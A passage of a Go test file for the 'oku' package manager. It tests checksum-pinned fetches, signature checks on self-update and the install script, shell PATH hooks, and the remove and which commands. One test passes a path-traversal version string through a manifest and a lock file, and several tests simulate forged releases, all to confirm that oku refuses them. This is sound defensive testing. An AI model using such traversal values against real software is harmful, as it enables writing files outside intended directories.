		t.Fatalf("with strip = 1 the built program printed %q", got)
	}

	report, err := other.run(t, "", "manifest", "lint", other.buildManifest(t, false, "",
		"[[build.step]]\npatch = { strip = 1 }\n"+installTool))
	if err == nil || !strings.Contains(report, "a patch step needs file") {
		t.Fatalf("lint accepted a patch step without a file:\n%s", report)
	}
}

func TestB51FetchStepNeedsASha256AndDownloadsWithOne(t *testing.T) {
	m := newMachine(t)

	source := filepath.Join(m.fixtures, "tool.sh")
	must(t, os.WriteFile(source, []byte(script), 0o644))

	digest := sha256.Sum256([]byte(script))
	build := "[[build.step]]\nrun = \"cp tool.sh tool && chmod +x tool\"\nshell = \"sh\"\n" +
		"when = [{ os = \"darwin\" }, { os = \"linux\" }]\n" + installTool

	unpinned := m.buildManifest(t, false, "", fmt.Sprintf(
		"[[build.step]]\nfetch = { url = \"file://%s\", to = \"tool.sh\" }\n", source,
	)+build)

	report, err := m.run(t, "", "manifest", "lint", unpinned)
	if err == nil || !strings.Contains(report, "a fetch step needs sha256 or sha256_url") {
		t.Fatalf("lint accepted a fetch step without sha256:\n%s", report)
	}

	pinned := m.buildManifest(t, false, "", fmt.Sprintf(
		"[[build.step]]\nfetch = { url = \"file://%s\", sha256 = %q, to = \"tool.sh\" }\n",
		source, hex.EncodeToString(digest[:]),
	)+build)

	_, err = m.run(t, "", "manifest", "lint", pinned)
	must(t, err)

	_, err = m.run(t, "", "add", pinned, "--yes")
	must(t, err)

	if got := m.toolOutput(t); got != "hello from tool" {
		t.Fatalf("the program built from the fetched file printed %q", got)
	}

	// A checksum file that upstream publishes beside the file works in place of
	// sha256, and a digest in it that the download does not match stops the build.
	for sum, ok := range map[string]bool{hex.EncodeToString(digest[:]): true, strings.Repeat("0", 64): false} {
		checksums := filepath.Join(t.TempDir(), "tool.sh.sha256")
		must(t, os.WriteFile(checksums, []byte(sum+"  tool.sh\n"), 0o644))

		published := newMachine(t)
		must(t, os.WriteFile(filepath.Join(published.fixtures, "tool.sh"), []byte(script), 0o644))

		ref := published.buildManifest(t, false, "", fmt.Sprintf(
			"[[build.step]]\nfetch = { url = \"file://%s\", sha256_url = \"file://%s\", to = \"tool.sh\" }\n",
			filepath.Join(published.fixtures, "tool.sh"), checksums,
		)+build)

		_, err := published.run(t, "", "manifest", "lint", ref)
		must(t, err)

		if _, err := published.run(t, "", "add", ref, "--yes"); (err == nil) != ok {
			t.Fatalf("a fetch with a checksum file that names %s: add returned %v", sum, err)
		}
	}

	wrong := newMachine(t)
	must(
		t,
		os.WriteFile(filepath.Join(wrong.fixtures, "tool.sh"), []byte(script+"# changed\n"), 0o644),
	)

	changed := wrong.buildManifest(t, false, "", fmt.Sprintf(
		"[[build.step]]\nfetch = { url = \"file://%s\", sha256 = %q, to = \"tool.sh\" }\n",
		filepath.Join(wrong.fixtures, "tool.sh"), hex.EncodeToString(digest[:]),
	)+build)

	if _, err := wrong.run(t, "", "add", changed, "--yes"); err == nil {
		t.Fatal("a fetched file that does not match its sha256 was accepted")
	}

	if len(wrong.storeEntries(t)) != 0 {
		t.Fatal("a build whose fetch failed left something in the store")
	}
}

func TestB97UninstallLeavesAProjectsListAndLockAlone(t *testing.T) {
	m := newMachine(t)
	project := m.hookProject(t)

	read := func() string {
		var both []string

		for _, name := range []string{"oku.toml", "oku.lock"} {
			data, err := os.ReadFile(filepath.Join(project, name))
			must(t, err)

			both = append(both, string(data))
		}

		return strings.Join(both, "\n---\n")
	}

	before := read()
	if !strings.Contains(before, "ptool") {
		t.Fatalf("the project has no list and lock to protect:\n%s", before)
	}

	_, err := m.run(t, "", "self", "uninstall", "--yes")
	must(t, err)

	if exists(m.data) {
		t.Fatal("uninstall left the data directory, so this test proves nothing")
	}

	if after := read(); after != before {
		t.Fatalf("uninstall changed the project's files:\n%s\nwas\n%s", after, before)
	}
}

// releaseWith serves every release of owner/tool with an oku binary for this
// platform and its signature by secret for the release tag, as the release
// workflow signs it.
func (m *machine) releaseWith(t *testing.T, body, tag string, secret minisign.PrivateKey) {
	t.Helper()

	name := "oku-" + runtime.GOOS + "-" + runtime.GOARCH
	binary := filepath.Join(m.fixtures, name)
	must(t, os.WriteFile(binary, []byte(body), 0o755))

	sign := func(path, comment string) {
		data, err := os.ReadFile(path)
		must(t, err)

		reader := minisign.NewReader(bytes.NewReader(data))
		_, err = io.Copy(io.Discard, reader)
		must(t, err)
		must(t, os.WriteFile(path+".minisig", reader.SignWithComments(secret, comment, ""), 0o644))
	}

	sign(binary, "oku "+tag)

	// The release workflow signs the checksums of a nightly with its full
	// version. inferServer makes each release from commit 7777777.
	sum := sha256.Sum256([]byte(body))
	checksums := filepath.Join(m.fixtures, "checksums.txt")
	must(t, os.WriteFile(checksums, fmt.Appendf(nil, "%x  %s\n", sum, name), 0o644))

	comment := "oku " + tag
	if tag == "nightly" {
		comment = "oku nightly-20260927000000-7777777"
	}

	sign(checksums, comment)

	inferServer(t, m, map[string]string{
		name: binary, name + ".minisig": binary + ".minisig",
		"checksums.txt": checksums, "checksums.txt.minisig": checksums + ".minisig",
	})
	m.opts.ReleaseRepo = "owner/tool"
}

func TestB92SelfUpdateReplacesTheBinaryOnlyAfterItsSignatureChecksOut(t *testing.T) {
	m := newMachine(t)

	public, secret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)
	_, stranger, err := minisign.GenerateKey(rand.Reader)
	must(t, err)

	current := func() string {
		data, err := os.ReadFile(m.exe)
		must(t, err)

		return string(data)
	}

	m.releaseWith(t, "the new oku", "v1.4.0", secret)

	// Without an override oku trusts only its built-in release key, which did not
	// sign this test release.
	if _, err := m.run(t, "", "self", "update"); err == nil ||
		!strings.Contains(err.Error(), "is not signed by") || current() != "binary" {
		t.Fatalf("a release that the built-in key did not sign should be refused, got %v", err)
	}

	m.opts.ReleaseKey = public.String()

	out, err := m.run(t, "", "self", "update", "--check")
	must(t, err)

	if !strings.Contains(out, "1.4.0 is available") || !strings.Contains(out, "run `oku self update` to take it") ||
		current() != "binary" {
		t.Fatalf("--check should report and change nothing:\n%s", out)
	}

	forged := newMachine(t)
	forged.opts.ReleaseKey = public.String()
	forged.releaseWith(t, "a forged oku", "v1.4.0", stranger)

	if _, err := forged.run(t, "", "self", "update"); err == nil ||
		!strings.Contains(err.Error(), "is not signed by") {
		t.Fatalf("want a refusal for a release the key did not sign, got %v", err)
	}

	if data, _ := os.ReadFile(forged.exe); string(data) != "binary" {
		t.Fatalf("a forged release replaced the binary with %q", data)
	}

	out, err = m.run(t, "", "self", "update")
	must(t, err)

	if current() != "the new oku" || !strings.Contains(out, "to 1.4.0") {
		t.Fatalf("self update did not replace the binary:\n%s", out)
	}

	if info, err := os.Stat(m.exe); err != nil || info.Mode().Perm()&0o100 == 0 {
		t.Fatal("the new binary is not executable")
	}

	m.opts.Version = "1.4.0"

	out, err = m.run(t, "", "self", "update")
	must(t, err)

	if !strings.Contains(out, "is the newest release") {
		t.Fatalf("an up to date oku should say so:\n%s", out)
	}
}

func TestB246SelfUpdateRefusesABinaryThatTheKeySignedForAnotherRelease(t *testing.T) {
	m := newMachine(t)

	public, secret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)

	m.opts.ReleaseKey = public.String()

	// An older release, signed by the release key, served as the newest one.
	m.releaseWith(t, "an older oku", "v1.3.0", secret)

	_, err = m.run(t, "", "self", "update")
	if err == nil || !strings.Contains(err.Error(), `the signature is for "oku v1.3.0", not "oku v1.4.0"`) {
		t.Fatalf("want a refusal that names both releases, got %v", err)
	}

	if data, _ := os.ReadFile(m.exe); string(data) != "binary" {
		t.Fatalf("a binary signed for another release replaced oku with %q", data)
	}
}

func TestB111SelfUpdateNightlyTakesTheNightlyBuildAfterTheSameCheck(t *testing.T) {
	public, secret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)
	_, stranger, err := minisign.GenerateKey(rand.Reader)
	must(t, err)

	forged := newMachine(t)
	forged.opts.ReleaseKey = public.String()
	forged.releaseWith(t, "a forged oku", "nightly", stranger)

	if _, err := forged.run(t, "", "self", "update", "--nightly"); err == nil ||
		!strings.Contains(err.Error(), "is not signed by") {
		t.Fatalf("want a refusal for a nightly the key did not sign, got %v", err)
	}

	if data, _ := os.ReadFile(forged.exe); string(data) != "binary" {
		t.Fatalf("a forged nightly replaced the binary with %q", data)
	}

	m := newMachine(t)
	m.opts.ReleaseKey = public.String()
	m.releaseWith(t, "the nightly oku", "nightly", secret)

	out, err := m.run(t, "", "self", "update", "--nightly")
	must(t, err)

	if data, _ := os.ReadFile(m.exe); string(data) != "the nightly oku" ||
		!strings.Contains(out, "nightly 7777777") {
		t.Fatalf("self update --nightly did not replace the binary:\n%s", out)
	}

	// The nightly tag moves, so the same url serves another build the next day.
	m.releaseWith(t, "the next nightly oku", "nightly", secret)

	_, err = m.run(t, "", "self", "update", "--nightly")
	must(t, err)

	if data, _ := os.ReadFile(m.exe); string(data) != "the next nightly oku" {
		t.Fatalf("self update --nightly installed %q from an earlier download", data)
	}

	m.opts.Version = "nightly-20260921010203-7777777"

	must(t, os.WriteFile(m.exe, []byte("binary"), 0o755))

	out, err = m.run(t, "", "self", "update", "--nightly")
	must(t, err)

	if data, _ := os.ReadFile(m.exe); string(data) != "binary" ||
		!strings.Contains(out, "is the newest nightly build") {
		t.Fatalf("self update --nightly replaced the build it already is:\n%s", out)
	}
}

func TestB425SelfUpdateRefusesAnOlderNightlyServedAsTheNewest(t *testing.T) {
	public, secret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)

	m := newMachine(t)
	m.opts.ReleaseKey = public.String()
	m.releaseWith(t, "an older nightly oku", "nightly", secret)

	// This build is newer than the one the checksums are signed for.
	m.opts.Version = "nightly-20260928000000-aaaaaaa"

	if _, err := m.run(t, "", "self", "update", "--nightly"); err == nil || !strings.Contains(err.Error(), "is not newer than") {
		t.Fatalf("want an older nightly refused, got %v", err)
	}

	// The checksums of another commit, and a binary they do not list.
	m.opts.Version = "test"
	checksums := filepath.Join(m.fixtures, "checksums.txt")

	for name, edit := range map[string]func(){
		"commit": func() { resignChecksums(t, checksums, secret, "oku nightly-20260927000000-1234567") },
		"digest": func() {
			must(t, os.WriteFile(checksums, []byte("0000  oku-"+runtime.GOOS+"-"+runtime.GOARCH+"\n"), 0o644))
			resignChecksums(t, checksums, secret, "oku nightly-20260927000000-7777777")
		},
	} {
		m.releaseWith(t, "a nightly oku", "nightly", secret)
		edit()

		if _, err := m.run(t, "", "self", "update", "--nightly"); err == nil {
			t.Fatalf("%s: self update took checksums that do not fit the release", name)
		}
	}

	if data, _ := os.ReadFile(m.exe); string(data) != "binary" {
		t.Fatalf("a refused nightly replaced oku with %q", data)
	}
}

// resignChecksums signs the checksums file at path again with comment.
func resignChecksums(t *testing.T, path string, secret minisign.PrivateKey, comment string) {
	t.Helper()

	data, err := os.ReadFile(path)
	must(t, err)

	reader := minisign.NewReader(bytes.NewReader(data))
	_, err = io.Copy(io.Discard, reader)
	must(t, err)
	must(t, os.WriteFile(path+".minisig", reader.SignWithComments(secret, comment, ""), 0o644))
}

func TestB221SelfUpdateKeepsANightlyAndTakesANamedRelease(t *testing.T) {
	public, secret, err := minisign.GenerateKey(rand.Reader)
	must(t, err)

	m := newMachine(t)
	m.opts.ReleaseKey = public.String()
	m.opts.Version = "nightly-20260921010203-1111111"
	m.releaseWith(t, "the release oku", "v1.4.0", secret)

	current := func() string {
		data, err := os.ReadFile(m.exe)
		must(t, err)

		return string(data)
	}

	if _, err := m.run(t, "", "self", "update"); err == nil || !strings.Contains(err.Error(), "--nightly") ||
		!strings.Contains(err.Error(), "--release") || current() != "binary" {
		t.Fatalf("a bare run on a nightly build should refuse and name --nightly and --release, got %v", err)
	}

	// Without the check, --nightly would fail later on the signature of this
	// release, so the error must be the one about the flags.
	if _, err := m.run(t, "", "self", "update", "--nightly", "--release"); err == nil ||
		!strings.Contains(err.Error(), "exclude each other") {
		t.Fatalf("--nightly with --release should be refused as flags that exclude each other, got %v", err)
	}

	out, err := m.run(t, "", "self", "update", "--release")
	must(t, err)

	if current() != "the release oku" || !strings.Contains(out, "to 1.4.0") ||
		!strings.Contains(out, "releases/tag/v1.4.0") {
		t.Fatalf("--release did not go to the newest release with its link:\n%s", out)
	}

	m.opts.Version = "1.4.0"
	m.releaseWith(t, "the older oku", "v1.3.0", secret)

	out, err = m.run(t, "", "self", "update", "--to", "v1.3.0")
	must(t, err)

	if current() != "the older oku" || !strings.Contains(out, "to 1.3.0") {
		t.Fatalf("--to did not take the named release:\n%s", out)
	}

	m.opts.Version = "1.3.0"

	out, err = m.run(t, "", "self", "update", "--to", "v1.3.0")
	must(t, err)

	if !strings.Contains(out, "is release v1.3.0 already") {
		t.Fatalf("--to the running release should say so:\n%s", out)
	}

	if _, err := m.run(t, "", "self", "update", "--to", "v9.9.9"); err == nil ||
		!strings.Contains(err.Error(), "v9.9.9") {
		t.Fatalf("--to a release that does not exist should fail and name it, got %v", err)
	}
}

func TestB408AVersionThatCannotNameAStoreDirectoryIsRefused(t *testing.T) {
	m := newMachine(t)
	root := filepath.Dir(filepath.Dir(m.config))

	// escaped reports a file or directory named after the escape anywhere under
	// the machine's root.
	escaped := func() string {
		var found string

		_ = filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
			if err == nil && strings.HasPrefix(d.Name(), "escaped") {
				found = path
			}

			return nil
		})

		return found
	}

	archive, sum := m.archive(t, "tool", map[string]string{"tool": script})
	path := filepath.Join(m.fixtures, "bad.toml")
	must(t, os.WriteFile(path, fmt.Appendf(nil, `[package]
name = "tool"
[version]
value = "../../../../escaped"
[[artifact]]
url = "file://%s"
sha256 = "%s"
bin = ["tool"]
`, archive, sum), 0o644))

	if out, err := m.run(t, "", "add", path); err == nil || !strings.Contains(err.Error(), "path separator") {
		t.Fatalf("a manifest version with a path separator should be refused, got %v:\n%s", err, out)
	}

	// A lock from a repo pins the version sync installs.
	_, err := m.run(t, "", "add", m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`))
	must(t, err)

	lockPath := filepath.Join(m.config, "oku.lock")
	locked, err := os.ReadFile(lockPath)
	must(t, err)
	must(t, os.WriteFile(lockPath,
		[]byte(strings.ReplaceAll(string(locked), "'1.2.3'", "'../../../../escaped'")), 0o644))
	must(t, removeAll(filepath.Join(m.data, "store")))

	if out, err := m.run(t, "", "sync"); err == nil || !strings.Contains(err.Error(), "path separator") {
		t.Fatalf("a locked version with a path separator should be refused, got %v:\n%s", err, out)
	}

	if found := escaped(); found != "" {
		t.Fatalf("oku wrote %s", found)
	}
}

func TestB93InstallScriptPutsOneBinaryInPlaceAndEditsNothing(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("install.ps1 is covered by the live test on the Windows runner")
	}

	root := t.TempDir()
	home := filepath.Join(root, "home")
	download := filepath.Join(root, "release", "latest", "download")
	must(t, os.MkdirAll(download, 0o755))
	must(t, os.MkdirAll(home, 0o755))
	must(t, os.WriteFile(filepath.Join(home, ".zshrc"), []byte("# mine\n"), 0o644))

	name := "oku-" + runtime.GOOS + "-" + runtime.GOARCH
	body := []byte("#!/bin/sh\ncase \"$*\" in \"self man\") echo wrote the man pages ;; *) echo oku ;; esac\n")
	must(t, os.WriteFile(filepath.Join(download, name), body, 0o644))

	digest := sha256.Sum256(body)
	must(t, os.WriteFile(filepath.Join(download, "checksums.txt"),
		fmt.Appendf(nil, "%s  %s\n", hex.EncodeToString(digest[:]), name), 0o644))

	server := httptest.NewServer(http.FileServer(http.Dir(filepath.Join(root, "release"))))
	t.Cleanup(server.Close)

	install := func(homeDir string) (string, error) {
		cmd := exec.Command("sh", filepath.Join("..", "..", "install.sh"))
		cmd.Env = []string{
			"HOME=" + homeDir, "SHELL=/bin/zsh", "PATH=" + os.Getenv("PATH"),
			"OKU_RELEASE_URL=" + server.URL,
		}

		out, err := cmd.CombinedOutput()

		return string(out), err
	}

	out, err := install(home)
	if err != nil {
		t.Fatalf("install.sh: %v\n%s", err, out)
	}

	installed := filepath.Join(home, ".local", "bin", "oku")
	if info, err := os.Stat(installed); err != nil || info.Mode().Perm()&0o100 == 0 {
		t.Fatalf("no executable at %s:\n%s", installed, out)
	}

	if !strings.Contains(out, shellhook.Line("zsh", "$HOME/.local/bin/oku")) ||
		!strings.Contains(out, "~/.zshrc") {
		t.Fatalf("install.sh did not print the hook line and the file it goes into:\n%s", out)
	}

	if rc, _ := os.ReadFile(filepath.Join(home, ".zshrc")); string(rc) != "# mine\n" {
		t.Fatalf("install.sh edited the shell startup file: %q", rc)
	}

	if !strings.Contains(out, "installed oku at") || !strings.Contains(out, "oku doctor") {
		t.Fatalf("install.sh did not print the version and the next steps:\n%s", out)
	}

	if !strings.Contains(out, "wrote the man pages") {
		t.Fatalf("install.sh did not have oku write its man pages:\n%s", out)
	}

	// A second install finds the hook line and does not ask for it again.
	must(t, os.WriteFile(filepath.Join(home, ".zshrc"),
		[]byte("# mine\n"+shellhook.Line("zsh", "$HOME/.local/bin/oku")+"\n"), 0o644))

	out, err = install(home)
	if err != nil {
		t.Fatalf("second install.sh: %v\n%s", err, out)
	}

	if !strings.Contains(out, "already loads oku") || strings.Contains(out, "one step left") {
		t.Fatalf("install.sh asked for the hook line that ~/.zshrc has:\n%s", out)
	}

	must(t, os.WriteFile(filepath.Join(download, name), append(body, 'x'), 0o644))

	other := filepath.Join(root, "other")
	must(t, os.MkdirAll(other, 0o755))

	if out, err := install(other); err == nil || !strings.Contains(out, "sha256") {
		t.Fatalf("install.sh accepted a binary that does not match checksums.txt:\n%s", out)
	}

	if exists(filepath.Join(other, ".local", "bin", "oku")) {
		t.Fatal("a refused install left a binary behind")
	}
}

func TestB403InstallScriptChecksTheSignatureAndItsComment(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("install.ps1 is covered by the live test on the Windows runner")
	}

	root := t.TempDir()
	download := filepath.Join(root, "release", "download", "v0.0.2")
	must(t, os.MkdirAll(download, 0o755))

	name := "oku-" + runtime.GOOS + "-" + runtime.GOARCH
	body := []byte("#!/bin/sh\necho oku\n")
	must(t, os.WriteFile(filepath.Join(download, name), body, 0o644))
	must(t, os.WriteFile(filepath.Join(download, name+".minisig"), []byte("sig"), 0o644))

	digest := sha256.Sum256(body)
	must(t, os.WriteFile(filepath.Join(download, "checksums.txt"),
		fmt.Appendf(nil, "%s  %s\n", hex.EncodeToString(digest[:]), name), 0o644))

	server := httptest.NewServer(http.FileServer(http.Dir(filepath.Join(root, "release"))))
	t.Cleanup(server.Close)

	// A fake minisign behaves like the real one: -Q prints the signed comment,
	// and a signature that does not verify exits 1.
	fake := filepath.Join(root, "fake")
	must(t, os.MkdirAll(fake, 0o755))
	must(t, os.WriteFile(filepath.Join(fake, "minisign"),
		[]byte("#!/bin/sh\necho \"$FAKE_COMMENT\"\nexit \"${FAKE_EXIT:-0}\"\n"), 0o755))

	install := func(path string, env ...string) (string, bool) {
		home := t.TempDir()
		cmd := exec.Command("sh", filepath.Join("..", "..", "install.sh"))
		cmd.Env = append([]string{
			"HOME=" + home, "SHELL=/bin/sh", "PATH=" + path,
			"OKU_RELEASE_URL=" + server.URL, "OKU_VERSION=v0.0.2",
		}, env...)

		out, err := cmd.CombinedOutput()
		_, statErr := os.Stat(filepath.Join(home, ".local", "bin", "oku"))

		if (err == nil) != (statErr == nil) {
			t.Fatalf("install.sh exited %v, and the binary exists is %v:\n%s", err, statErr == nil, out)
		}

		return string(out), err == nil
	}

	withFake := fake + string(os.PathListSeparator) + os.Getenv("PATH")

	if out, ok := install(withFake, "FAKE_COMMENT=oku v0.0.2"); !ok ||
		!strings.Contains(out, "checked the minisign signature") {
		t.Fatalf("a signature for the release asked for should install:\n%s", out)
	}

	if out, ok := install(withFake, "FAKE_COMMENT=oku v0.0.1"); ok || !strings.Contains(out, "not oku v0.0.2") {
		t.Fatalf("a signature for another release should be refused:\n%s", out)
	}

	if out, ok := install(withFake, "FAKE_EXIT=1"); ok || !strings.Contains(out, "not from oku's release key") {
		t.Fatalf("a signature that does not verify should be refused:\n%s", out)
	}

	if _, err := exec.LookPath("minisign"); err == nil {
		t.Log("minisign is on PATH, so the case without it is not run")

		return
	}

	if out, ok := install(os.Getenv("PATH"), "OKU_REQUIRE_SIGNATURE=1"); ok ||
		!strings.Contains(out, "minisign is not installed") {
		t.Fatalf("OKU_REQUIRE_SIGNATURE=1 without minisign should refuse:\n%s", out)
	}
}

func TestB341HookFindsProgramsOfANewGeneration(t *testing.T) {
	m := newMachine(t)

	manifest := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)
	_, err := m.run(t, "", "add", manifest)
	must(t, err)

	// The hook runs the binary for its completions, so the fake one must run.
	must(t, os.WriteFile(m.exe, []byte("#!/bin/sh\n"), 0o755))

	// A second tool comes after the profile on PATH, as a global npm package would.
	other := t.TempDir()
	otherTool := []byte("#!/bin/sh\necho other tool\n")
	must(t, os.WriteFile(filepath.Join(other, "tool"), otherTool, 0o755))

	for _, shell := range []string{"bash", "zsh"} {
		path, err := exec.LookPath(shell)
		if err != nil {
			continue
		}

		code, err := m.run(t, "", "hook", shell)
		must(t, err)

		// The shell runs tool and waits while oku changes the profile. Then it runs
		// the hook, as its next prompt would, and runs tool again.
		session := code + "\ntool\nread _; _oku_hook; tool\nread _; _oku_hook; tool"
		cmd := exec.Command(path, "-c", session)
		cmd.Env = []string{"PATH=/usr/bin:/bin:" + other, "HOME=" + t.TempDir()}
		out, write := io.Pipe()
		cmd.Stdout, cmd.Stderr = write, write
		stdin, err := cmd.StdinPipe()
		must(t, err)
		must(t, cmd.Start())

		lines := bufio.NewReader(out)
		for i, step := range []struct {
			args []string
			want string
		}{
			{nil, "hello from tool"},
			{[]string{"remove", "tool"}, "other tool"},
			{[]string{"add", manifest}, "hello from tool"},
		} {
			if i > 0 {
				_, err := m.run(t, "", step.args...)
				must(t, err)
				_, err = io.WriteString(stdin, "\n")
				must(t, err)
			}

			line, err := lines.ReadString('\n')
			if err != nil || strings.TrimSpace(line) != step.want {
				t.Fatalf("%s after %v: want %q, got %q %v", shell, step.args, step.want, line, err)
			}
		}

		must(t, cmd.Wait())
	}
}

func TestB105OneHookLineSetsUpPathForOkuAndItsPrograms(t *testing.T) {
	m := newMachine(t)

	_, err := m.run(
		t,
		"",
		"add",
		m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`),
	)
	must(t, err)

	bin := filepath.Dir(m.profile("bin", "tool"))
	okuDir := filepath.Dir(m.exe)

	// The hook runs the binary for its completions, so the fake one must run.
	must(t, os.WriteFile(m.exe, []byte("#!/bin/sh\n"), 0o755))

	for shell, show := range map[string]string{
		"bash": `printf '%s' "$PATH"`, "zsh": `printf '%s' "$PATH"`, "fish": `string join : $PATH`,
	} {
		path, err := exec.LookPath(shell)
		if err != nil {
			continue
		}

		code, err := m.run(t, "", "hook", shell)
		must(t, err)

		// A login shell that tmux starts inherits oku's directories, and puts the
		// system's in front of them.
		for _, start := range []string{"/usr/bin:/bin", "/usr/bin:/bin:" + okuDir + ":" + bin} {
			// The hook is loaded twice, as it is when a startup file is sourced again.
			cmd := exec.Command(path, "-c", code+"\n"+code+"\n"+show+"; echo; tool")
			cmd.Env = []string{"PATH=" + start, "HOME=" + t.TempDir()}

			out, err := cmd.CombinedOutput()
			if err != nil {
				t.Fatalf("%s: %v\n%s", shell, err, out)
			}

			lines := strings.Split(strings.TrimSpace(string(out)), "\n")
			// A system startup file may add directories of its own after these two.
			if front := bin + ":" + okuDir + ":"; !strings.HasPrefix(lines[0], front) ||
				strings.Count(lines[0], bin) != 1 {
				t.Fatalf("%s from %s: PATH should start with %q once, got %q", shell, start, front, lines[0])
			}

			if lines[len(lines)-1] != "hello from tool" {
				t.Fatalf("%s: the installed program does not run by name:\n%s", shell, out)
			}
		}
	}

	t.Setenv("SHELL", "/bin/zsh")
	t.Setenv("PATH", "/usr/bin:/bin")

	out, err := m.run(
		t,
		"",
		"add",
		m.manifest(t, "other", map[string]string{"other": script}, `bin = ["other"]`),
	)
	must(t, err)

	if !strings.Contains(out, "~/.zshrc") || !strings.Contains(out, "hook zsh") {
		t.Fatalf("add did not say which line goes into which file:\n%s", out)
	}
}

func TestB176WaitsSayWhatTheyWaitFor(t *testing.T) {
	m := newMachine(t)

	out, err := m.run(
		t,
		"",
		"add",
		"--yes",
		m.buildManifest(t, false, `needs = ["sh"]`, writeTool+installTool),
	)
	must(t, err)

	if !strings.Contains(out, "tool 1.0.0: building, step 1 of 2 (run)\n") {
		t.Fatalf("add did not say which build step it waited for:\n%s", out)
	}

	script := "#!/bin/sh\necho hi\n"

	out, err = m.run(
		t,
		"",
		"add",
		m.manifest(t, "other", map[string]string{"other": script}, `bin = ["other"]`),
	)
	must(t, err)

	for _, want := range []string{"other 1.2.3: downloading file://", "other 1.2.3: unpacking other"} {
		if !strings.Contains(out, want) {
			t.Fatalf("add did not print %q:\n%s", want, out)
		}
	}
}

func TestB195RemoveTakesSeveralNamesInOneGeneration(t *testing.T) {
	m := newMachine(t)
	first := m.manifest(t, "first", map[string]string{"first": script}, `bin = ["first"]`)
	second := m.manifest(t, "second", map[string]string{"second": script}, `bin = ["second"]`)

	for _, ref := range []string{first, second} {
		_, err := m.run(t, "", "add", ref)
		must(t, err)
	}

	if _, err := m.run(t, "", "remove", "first", "nothing"); err == nil ||
		!strings.Contains(err.Error(), "nothing is not installed, so nothing was removed") {
		t.Fatalf("remove with an unknown name: %v", err)
	}

	if !exists(m.profile("bin", "first")) {
		t.Fatal("a failed remove dropped first")
	}

	out, err := m.run(t, "", "remove", "first", "second")
	must(t, err)

	if !strings.Contains(out, "removed first second") {
		t.Fatalf("remove output:\n%s", out)
	}

	if exists(m.profile("bin", "first")) || exists(m.profile("bin", "second")) {
		t.Fatal("a program is still in the profile")
	}

	gens, err := m.run(t, "", "generations")
	must(t, err)

	if strings.Count(gens, "\n") != 3 {
		t.Fatalf("want three generations, add, add and one remove:\n%s", gens)
	}
}

func TestB196WhichNamesThePackageOfAProgram(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`)

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	t.Setenv("PATH", filepath.Dir(m.profile("bin", "tool")))

	out, err := m.run(t, "", "which", "tool")
	must(t, err)

	// The profile's link ends in /tool too, so the path must be the one in the store.
	if !strings.Contains(out, "tool 1.2.3") || !strings.Contains(out, filepath.Join("store", "tool-1.2.3-")) {
		t.Fatalf("which does not name the package and its file in the store:\n%s", out)
	}

	shadow := filepath.Join(t.TempDir(), "shadow")
	must(t, os.MkdirAll(shadow, 0o755))
	must(t, os.WriteFile(filepath.Join(shadow, "tool"), []byte(script), 0o755))
	t.Setenv("PATH", shadow+string(os.PathListSeparator)+filepath.Dir(m.profile("bin", "tool")))

	out, err = m.run(t, "", "which", "tool")
	must(t, err)

	if !strings.Contains(out, "PATH runs "+filepath.Join(shadow, "tool")+" instead") {
		t.Fatalf("which does not report the shadow:\n%s", out)
	}

	if _, err := m.run(t, "", "which", "nothing"); err == nil ||
		!strings.Contains(err.Error(), "no program named nothing") {
		t.Fatalf("which for an unknown program: %v", err)
	}

	// Inside a project, a program from the global profile is still found.
	project := filepath.Join(m.fixtures, "work", "api")
	must(t, os.MkdirAll(project, 0o755))
	must(t, os.WriteFile(filepath.Join(project, "oku.toml"), []byte("# api tools\n"), 0o644))

	m.opts.WorkDir = project
	t.Setenv("PATH", filepath.Dir(m.profile("bin", "tool")))

	out, err = m.run(t, "", "which", "tool")
	must(t, err)

	if !strings.Contains(out, "tool 1.2.3") {
		t.Fatalf("which inside a project:\n%s", out)
	}

	// A profile entry whose file in the store is gone says so. It used to call
	// the program one that oku did not install.
	for _, entry := range m.storeEntries(t) {
		must(t, removeAll(filepath.Join(m.data, "store", entry)))
	}

	if _, err := m.run(t, "", "which", "tool"); err == nil ||
		!strings.Contains(err.Error(), "cannot read the file it runs") {
		t.Fatalf("which for a program whose store file is gone: %v", err)
	}
}

// completer is a program that prints completions for the shell it is given, and
// fails on any other subcommand.
const completer = "#!/bin/sh\n" +
	"[ \"$1\" = completions ] || { echo \"no such subcommand: $1\" >&2; exit 3; }\n" +
	"echo \"complete $2\"\n"

func TestB214ArtifactCompletionsAreGeneratedByRunningTheDownload(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(
		t, "tool", map[string]string{"tool": completer},
		"bin = [\"tool\"]\ncompletions = { generate = \"tool completions {{shell}}\" }",
	)

	out, err := m.run(t, "", "add", ref)
	if err == nil || !strings.Contains(err.Error(), "--yes") ||
		!strings.Contains(out, "tool completions {{shell}}") {
		t.Fatalf("want the command shown and a refusal that names --yes, got %v\n%s", err, out)
	}

	if len(m.storeEntries(t)) != 0 {
		t.Fatal("the download ran without approval")
	}

	if out, err := m.run(t, "", "add", ref, "--yes"); err != nil {
		t.Fatalf("add --yes: %v\n%s", err, out)
	}

	for shell, file := range map[string]string{
		"fish": "tool.fish", "zsh": "_tool", "bash": "tool.bash",
	} {
		body, err := os.ReadFile(m.profile("share", "completions", shell, file))
		if err != nil || string(body) != "complete "+shell+"\n" {
			t.Fatalf("%s completions: %v %q", shell, err, body)
		}
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(locked), "commands = true") {
		t.Fatalf("the lock does not say the manifest ran a command:\n%s", locked)
	}
}

func TestB214CompletionsRunAProgramInAnAppBundleOrAWrap(t *testing.T) {
	for _, tc := range []struct {
		name     string
		files    map[string]string
		artifact string
	}{
		{
			"wrap",
			map[string]string{"tool.sh": completer},
			`bin = [{ name = "tool", run = "/bin/sh", args = ["{{pkg}}/tool.sh"] }]`,
		},
		{
			"app bundle",
